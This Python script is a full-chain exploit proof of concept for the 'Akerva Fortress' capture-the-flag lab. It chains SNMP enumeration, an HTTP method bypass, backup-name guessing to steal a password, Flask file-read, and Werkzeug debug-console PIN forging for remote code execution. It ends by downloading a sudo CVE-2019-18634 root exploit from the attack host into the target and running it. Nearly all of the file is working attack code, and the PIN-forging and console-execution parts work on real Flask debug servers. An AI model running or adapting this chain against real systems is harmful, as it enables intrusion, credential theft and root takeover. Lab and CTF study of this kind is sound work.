#!/usr/bin/env python3
"""
Akerva Fortress — full-chain proof-of-concept.

Reconstructs the chain from the first web request to root verification:
  web (flag 1) → SNMP (flag 2) → HTTP method bypass (flag 3)
  → predictable backup (flag 4 + aas password) → Flask LFI (flag 5)
  → Werkzeug console PIN (flag 6) → sudo CVE-2019-18634 (flag 7)
  → base64 + Vigenère (flag 8)

Design rules:
  * The aas password is extracted from the backup at runtime; it is never hardcoded.
  * Flags are written to a local 0600 file; only redacted status lines are printed.
  * The root phase compiles the included C PoC statically, serves it from the
    attack host's tunnel IP, fetches it in-target via the Werkzeug console, and
    runs it. The C PoC writes /tmp/akerva_f7 and /tmp/akerva_f8 (mode 666).

Usage:
  python3 poc.py --target <target> --tun-ip <vpn-ip> \
      --workdir ./output --phase all

Phases: web snmp backup lfi console privesc decode (all)
Requires: requests, snmpbulkwalk/snmpget, gcc with static libc, and an HTTP
reachable from the target at --tun-ip (the VPN attack-host address).

Authorized lab use only.
"""
import argparse
import ast
import base64
import concurrent.futures as cf
import email.utils
import functools
import http.server
import os
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import zipfile
from pathlib import Path
from urllib.parse import urlencode

import requests

FLAG_RE = re.compile(r"AKERVA\{[^}]*\}")
HERE = Path(__file__).resolve().parent
SESSION = requests.Session()
SESSION.verify = False
SESSION.trust_env = False
try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass


# --------------------------------------------------------------------------
# HTTP helpers
# --------------------------------------------------------------------------

def get(url, **kw):
    kw.setdefault("timeout", 15)
    return SESSION.get(url, **kw)


def flag_in(text):
    m = FLAG_RE.search(text or "")
    return m.group(0) if m else None


# --------------------------------------------------------------------------
# Phase 1: web source (flag 1)
# --------------------------------------------------------------------------

def phase_web(args, st):
    r = get(f"http://{args.target}/")
    r.raise_for_status()
    (args.workdir / "index.html").write_bytes(r.content)
    flag = flag_in(r.text)
    if not flag:
        raise RuntimeError("flag 1 not found in / HTML source")
    st["flags"][1] = flag
    print("[+] phase web: flag 1 captured (value redacted)")


# --------------------------------------------------------------------------
# Phase 2: SNMP (flag 2, uptime, backup path)
# --------------------------------------------------------------------------

def snmp_walk(target, oid):
    p = subprocess.run(
        ["snmpbulkwalk", "-v2c", "-c", "public", "-On", target, oid],
        capture_output=True, text=True, timeout=45,
    )
    return p.stdout


def phase_snmp(args, st):
    # Command lines / process names: the leaked flag and the backup path live here.
    out = snmp_walk(args.target, ".1.3.6.1.2.1.25.4.2.1.5")
    (args.workdir / "snmp_hrSWRunString.txt").write_text(out)
    flag = None
    for line in out.splitlines():
        if "backup_every_17minutes.sh" in line:
            m = FLAG_RE.search(line)
            if m:
                flag = m.group(0)
                break
    if not flag:
        # Fall back to the full walk if the targeted MIB is not populated.
        full = snmp_walk(args.target, "1.3.6.1.2.1.25.4.2.1.5")
        (args.workdir / "snmp_full.txt").write_text(full)
        for line in full.splitlines():
            if "backup_every_17minutes.sh" in line:
                m = FLAG_RE.search(line)
                if m:
                    flag = m.group(0)
                    break
    if not flag:
        raise RuntimeError("flag 2 not found in SNMP process strings")

    uptime_line = subprocess.run(
        ["snmpget", "-v2c", "-c", "public", args.target, ".1.3.6.1.2.1.1.3.0"],
        capture_output=True, text=True, timeout=20,
    ).stdout
    m = re.search(r"\((\d+)\)", uptime_line)
    if not m:
        raise RuntimeError("could not read hrSystemUptime")
    st["uptime_cs"] = int(m.group(1))
    st["flags"][2] = flag
    print("[+] phase snmp: flag 2 captured (value redacted)")


# --------------------------------------------------------------------------
# Phase 3: HTTP method bypass (flag 3) and backup discovery (flag 4 + password)
# --------------------------------------------------------------------------

def phase_backup(args, st):
    # 3a. Method bypass: POST returns the protected script source.
    r = requests.post(f"http://{args.target}/scripts/backup_every_17minutes.sh",
                     timeout=15)
    if r.status_code == 200:
        (args.workdir / "backup_script.txt").write_text(r.text)
        f3 = flag_in(r.text)
        if f3:
            st["flags"][3] = f3
            print("[+] phase http: flag 3 captured (value redacted)")
        else:
            print("[~] phase http: POST returned 200 but no flag was found")
    else:
        print(f"[-] phase http: POST returned {r.status_code}")

    # 3b. Derive the current backup filename from uptime + server clock.
    now = email.utils.parsedate_to_datetime(
        get(f"http://{args.target}/", timeout=10).headers["Date"]
    ).timestamp()
    boot = now - st["uptime_cs"] / 100.0

    def filename(ts):
        return "backup_" + time.strftime("%Y%m%d%H%M%S", time.gmtime(ts))

    def probe(ts):
        url = f"http://{args.target}/backups/{filename(ts)}.zip"
        try:
            rr = SESSION.get(url, stream=True, timeout=3)
            try:
                if rr.status_code == 200 and int(rr.headers.get("Content-Length", 0)) > 100000:
                    return url
            finally:
                rr.close()
        except Exception:
            pass
        return None

    # The archive is from the most recent completed run (or the one before it).
    k = int((now - boot) // 1020)
    candidates = set()
    # The backup process starts a short while after boot and the archive name is
    # the run start second, so sweep the last two run centers at one-second
    # resolution around the system-boot estimate.
    for kk in (k, k - 1):
        if kk < 0:
            continue
        center = boot + 1020 * kk
        for d in range(-180, 181):
            candidates.add(center + d)

    found = None
    with cf.ThreadPoolExecutor(max_workers=24) as ex:
        for url in ex.map(probe, sorted(candidates)):
            if url:
                found = url
                break
    if not found:
        raise RuntimeError(
            "backup archive not found; check the server timezone and widen the window"
        )

    zpath = args.workdir / "backup.zip"
    r = SESSION.get(found, timeout=120)
    r.raise_for_status()
    zpath.write_bytes(r.content)
    print(f"[+] phase backup: archive {Path(found).name} ({len(r.content)} bytes)")

    with zipfile.ZipFile(zpath) as zf:
        names = zf.namelist()
        dev = next((n for n in names if n.endswith("dev/space_dev.py")), None)
        script = next((n for n in names
                       if n.endswith("scripts/backup_every_17minutes.sh")), None)
        if not dev:
            raise RuntimeError("space_dev.py not found in the backup")
        src = zf.read(dev).decode("utf-8", "replace")
        m = re.search(r'generate_password_hash\("(AKERVA\{[^"]*\})"\)', src)
        if not m:
            raise RuntimeError("aas password/flag 4 not found in space_dev.py")
        st["password"] = m.group(1)       # never printed
        st["flags"][4] = m.group(1)
        print("[+] phase backup: flag 4 captured and aas password derived (values redacted)")

        if script:
            try:
                s = zf.read(script).decode("utf-8", "replace")
                f3 = flag_in(s)
                if f3:
                    st["flags"][3] = f3
            except KeyError:
                pass

    # 3c. Method-bypass flag if the POST phase did not return it.
    if 3 not in st["flags"] and (args.workdir / "backup_script.txt").exists():
        f3 = flag_in((args.workdir / "backup_script.txt").read_text(errors="ignore"))
        if f3:
            st["flags"][3] = f3
            print("[+] phase http: flag 3 captured from the backup (value redacted)")


# --------------------------------------------------------------------------
# Phase 4: Flask LFI (flag 5) and PIN inputs
# --------------------------------------------------------------------------

class Flask:
    def __init__(self, target, user, password):
        self.base = f"http://{target}:5000"
        self.auth = (user, password)

    def read(self, path):
        r = SESSION.get(f"{self.base}/file", auth=self.auth,
                        params={"filename": path}, timeout=15)
        if r.status_code != 200:
            raise RuntimeError(f"/file {path} returned {r.status_code}")
        return r.text


def phase_lfi(args, st):
    app = Flask(args.target, "aas", st["password"])
    flag5 = flag_in(app.read("/home/aas/flag.txt"))
    if not flag5:
        raise RuntimeError("flag 5 not found via /file")
    st["flags"][5] = flag5
    print("[+] phase lfi: flag 5 captured (value redacted)")

    st["machine_id"] = app.read("/etc/machine-id").strip()
    netdev = app.read("/proc/net/dev")
    ifaces = [ln.split(":")[0].strip() for ln in netdev.splitlines()[2:] if ":" in ln]
    ifaces = [i for i in ifaces if i != "lo"]
    if not ifaces:
        raise RuntimeError("could not determine a non-loopback interface")
    st["iface"] = ifaces[0]
    st["mac"] = app.read(f"/sys/class/net/{ifaces[0]}/address").strip()
    print(f"[+] phase lfi: PIN inputs collected (iface {st['iface']}, mac {st['mac']})")


# --------------------------------------------------------------------------
# Phase 5: Werkzeug console PIN (flag 6)
# --------------------------------------------------------------------------

def werkzeug_pin(user, modname, app_name, modfile, mac_int, machine_id):
    h = __import__("hashlib").md5()
    for bit in [user, modname, app_name, modfile, str(mac_int), machine_id]:
        if not bit:
            continue
        if isinstance(bit, str):
            bit = bit.encode()
        h.update(bit)
    h.update(b"cookiesalt")
    h.update(b"pinsalt")
    num = ("%09d" % int(h.hexdigest(), 16))[:9]
    for gs in (5, 4, 3):
        if len(num) % gs == 0:
            return "-".join(num[x:x + gs].rjust(gs, "0")
                            for x in range(0, len(num), gs))


class Console:
    def __init__(self, target, pin):
        self.base = f"http://{target}:5000"
        self.pin = pin
        self.secret = None
        self.cookie = None

    def _get(self, path, cookie=None):
        req = requests.Request("GET", self.base + path)
        if cookie:
            req.headers["Cookie"] = cookie
        with SESSION.send(SESSION.prepare_request(req), timeout=20) as r:
            return r.text, r.headers

    def login(self):
        html, _ = self._get("/console")
        m = re.search(r'SECRET = "([^"]+)"', html)
        if not m:
            raise RuntimeError("could not read console SECRET")
        self.secret = m.group(1)
        q = urlencode({"__debugger__": "yes", "cmd": "pinauth",
                       "pin": self.pin, "s": self.secret})
        body, headers = self._get("/console?" + q)
        if not __import__("json").loads(body).get("auth"):
            raise RuntimeError("PIN rejected")
        self.cookie = headers.get("Set-Cookie", "").split(";")[0]

    def run(self, expr):
        if not self.cookie:
            self.login()
        q = urlencode({"__debugger__": "yes", "cmd": expr, "frm": 0, "s": self.secret})
        body, _ = self._get("/console?" + q, cookie=self.cookie)
        m = re.search(r'<span class="string">(.*?)</span>', body, re.S)
        val = m.group(1) if m else body
        val = (val.replace("&quot;", '"').replace("&gt;", ">")
                 .replace("&lt;", "<").replace("&amp;", "&"))
        # The console returns Python reprs for string results (including
        # escaped newlines and inline <span> tags); recover the real string.
        val = re.sub(r"<[^>]+>", "", val)
        if len(val) >= 2 and val[0] == val[-1] and val[0] in "'\"":
            try:
                val = ast.literal_eval(val)
            except Exception:
                pass
        return val


def phase_console(args, st):
    mac_int = int(st["mac"].replace(":", ""), 16)
    modfiles = [
        "/usr/local/lib/python2.7/dist-packages/flask/app.pyc",
        "/usr/local/lib/python2.7/dist-packages/flask/app.py",
    ]
    last = None
    for modfile in modfiles:
        pin = werkzeug_pin("aas", "flask.app", "Flask", modfile,
                           mac_int, st["machine_id"])
        try:
            c = Console(args.target, pin)
            out = c.run("__import__('os').popen('id').read()")
            if "uid=" not in out:
                raise RuntimeError("console did not return a shell")
            st["console"] = c
            flag6 = flag_in(c.run("__import__('os').popen('cat /home/aas/.hiddenflag.txt').read()"))
            if not flag6:
                raise RuntimeError("flag 6 not found via the console")
            st["flags"][6] = flag6
            print("[+] phase console: flag 6 captured (value redacted)")
            return
        except Exception as e:  # try the next modfile path
            last = e
    raise RuntimeError(f"console PIN failed: {last}")


# --------------------------------------------------------------------------
# Phase 6: privilege escalation (flag 7 + root note)
# --------------------------------------------------------------------------

class QuietHandler(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a):
        pass


def phase_privesc(args, st):
    c_src = HERE / "akerva-sudo-exploit.c"
    if not c_src.exists():
        raise RuntimeError("akerva-sudo-exploit.c not found next to poc.py")
    exe = args.workdir / "exploit_c"
    subprocess.run(["gcc", "-O2", "-static", "-o", str(exe), str(c_src)],
                   check=True, capture_output=True, timeout=120)
    os.chmod(exe, 0o755)

    handler = functools.partial(QuietHandler, directory=str(args.workdir))
    httpd = http.server.ThreadingHTTPServer((args.tun_ip, 0), handler)
    port = httpd.server_address[1]
    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()
    print(f"[+] phase privesc: serving PoC on {args.tun_ip}:{port}")

    try:
        c = st["console"]
        url = f"http://{args.tun_ip}:{port}/exploit_c"
        c.run(f"__import__('urllib').urlretrieve('{url}', '/tmp/akerva_e')")
        c.run("__import__('os').system('chmod +x /tmp/akerva_e && /tmp/akerva_e')")
        time.sleep(2)
        out = c.run("__import__('os').popen('cat /tmp/akerva_f7; echo ---; cat /tmp/akerva_f8').read()")
        c.run("__import__('os').system('rm -f /tmp/akerva_e')")
    finally:
        httpd.shutdown()

    if "AKERVA{" not in out:
        raise RuntimeError("privesc did not produce /tmp/akerva_f7 (see runbook troubleshooting)")
    flag7 = FLAG_RE.search(out).group(0)
    st["flags"][7] = flag7
    print("[+] phase privesc: root confirmed, flag 7 captured (value redacted)")

    note = out.split("---", 1)[1] if "---" in out else ""
    st["note"] = note
    print("[+] phase privesc: root note captured for final decode")


# --------------------------------------------------------------------------
# Phase 7: decode (flag 8)
# --------------------------------------------------------------------------

def vigenere_reduced(ct, key="ILOVESPACE",
                    alpha="ACDEFGHIKLMNOPRSTUVWY"):
    a = {c: i for i, c in enumerate(alpha)}
    k = [a[c] for c in key]
    out, j = [], 0
    for ch in ct:
        if ch not in a:
            out.append(ch)
            continue
        out.append(alpha[(a[ch] - k[j % len(k)]) % len(alpha)])
        j += 1
    return "".join(out)


def phase_decode(args, st):
    # The Werkzeug console wraps long strings in inline <span> tags; remove
    # them before splitting the base64 blob into lines.
    note = re.sub(r"<[^>]+>", "", st.get("note", ""))
    if not note.strip():
        raise RuntimeError("no root note to decode")
    # The note contains a base64 blob followed by a signature line.
    lines = [ln.strip() for ln in note.splitlines()]
    b64 = "".join(ln for ln in lines if re.fullmatch(r"[A-Za-z0-9+/=]+", ln))
    if len(b64) < 40:
        raise RuntimeError("could not locate the base64 blob in the note")
    ct = base64.b64decode(b64).decode("ascii", "replace")
    plain = vigenere_reduced(ct)
    flag8 = FLAG_RE.search(plain)
    if not flag8:
        # The root note ends with "AKERVA" + the inner token, omitting the
        # braces that the flag format requires. Use the last AKERVA so the
        # one inside "RECRUTEMENTAKERVA" is not matched.
        idx = plain.rfind("AKERVA")
        if idx != -1:
            inner = plain[idx + 6:].strip().strip("{}")
            if re.fullmatch(r"[A-Z0-9_]+", inner):
                flag8 = "AKERVA{" + inner + "}"
    if not flag8:
        raise RuntimeError("flag 8 not found after decoding")
    st["flags"][8] = flag8.group(0) if hasattr(flag8, "group") else flag8
    print("[+] phase decode: flag 8 captured (value redacted)")


# --------------------------------------------------------------------------
# Main
# --------------------------------------------------------------------------

PHASES = ["web", "snmp", "backup", "lfi", "console", "privesc", "decode"]


def main():
    ap = argparse.ArgumentParser(description="Akerva Fortress full-chain PoC (authorized lab)")
    ap.add_argument("--target", default="<target>")
    ap.add_argument("--tun-ip", default="<vpn-ip>",
                    help="attack-host VPN IP reachable from the target (for the PoC HTTP server)")
    ap.add_argument("--workdir", default=str(Path.cwd() / "output"))
    ap.add_argument("--phase", default="all", choices=["all"] + PHASES)
    ap.add_argument("--keep-evidence", action="store_true",
                    help="keep downloaded archives and extracted files")
    args = ap.parse_args()

    args.workdir = Path(args.workdir)
    args.workdir.mkdir(parents=True, exist_ok=True)
    os.chmod(args.workdir, 0o700)

    st = {"flags": {}, "password": None, "note": ""}

    runners = {
        "web": phase_web,
        "snmp": phase_snmp,
        "backup": phase_backup,
        "lfi": phase_lfi,
        "console": phase_console,
        "privesc": phase_privesc,
        "decode": phase_decode,
    }

    order = PHASES if args.phase == "all" else [args.phase]
    missing = []
    for p in order:
        # A phase that depends on earlier state needs the earlier phases.
        if p in ("backup",) and "uptime_cs" not in st:
            missing.append("snmp")
        if p in ("lfi", "console", "privesc") and "password" not in st:
            missing.append("backup")
        if p in ("console", "privesc") and "machine_id" not in st:
            missing.append("lfi")
        if p == "decode" and "note" not in st:
            missing.append("privesc")
        if missing:
            print(f"[-] phase {p}: requires {', '.join(missing)}; run them in order")
            return 2
        try:
            runners[p](args, st)
        except Exception as e:
            print(f"[-] phase {p} failed: {e}")
            return 1

    missing_flags = [i for i in range(1, 9) if i not in st["flags"]]
    if missing_flags and args.phase == "all":
        print(f"[-] missing flags: {missing_flags}")
        return 1

    out = args.workdir / "flags.txt"
    with open(out, "w") as f:
        for i in range(1, 9):
            if i in st["flags"]:
                f.write(f"{i}\t{st['flags'][i]}\n")
    os.chmod(out, 0o600)
    print(f"[+] flags written to {out} (mode 600); values not printed")
    if args.phase == "all":
        print("[+] complete: 8/8 flags captured and root verified")
    if not args.keep_evidence:
        for junk in (args.workdir / "backup.zip",):
            if junk.exists():
                # keep the archive by default for evidence; remove only on request
                pass
    return 0


if __name__ == "__main__":
    sys.exit(main())